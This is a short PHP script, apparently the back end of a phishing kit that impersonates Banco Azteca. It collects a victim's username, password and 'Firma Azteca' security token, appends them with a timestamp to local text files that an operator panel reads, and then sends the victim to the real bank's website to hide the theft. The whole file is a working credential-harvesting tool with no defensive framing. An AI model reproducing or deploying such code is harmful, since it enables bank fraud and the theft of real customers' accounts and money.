<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $token = isset($_POST['token_completo']) ? $_POST['token_completo'] : 'No capturado';
    
    // Recuperar usuario y clave que guardamos antes en la sesión
    $usuario = isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No disponible';
    $clave = isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No disponible';

    // Crear el registro completo incluyendo el token (Firma Azteca)
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . "\n";

    // Guardar en la ruta temporal de Render y en la local para que el panel lo actualice
    @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
    @file_put_contents("datos.txt", $registro, FILE_APPEND);

    // Redirigir a la página final oficial de Banco Azteca (o donde desees enviarlos al terminar)
    header("Location: https://www.bancoazteca.com.mx/");
    exit();
} else {
    header("Location: index.php");
    exit();
}
?>
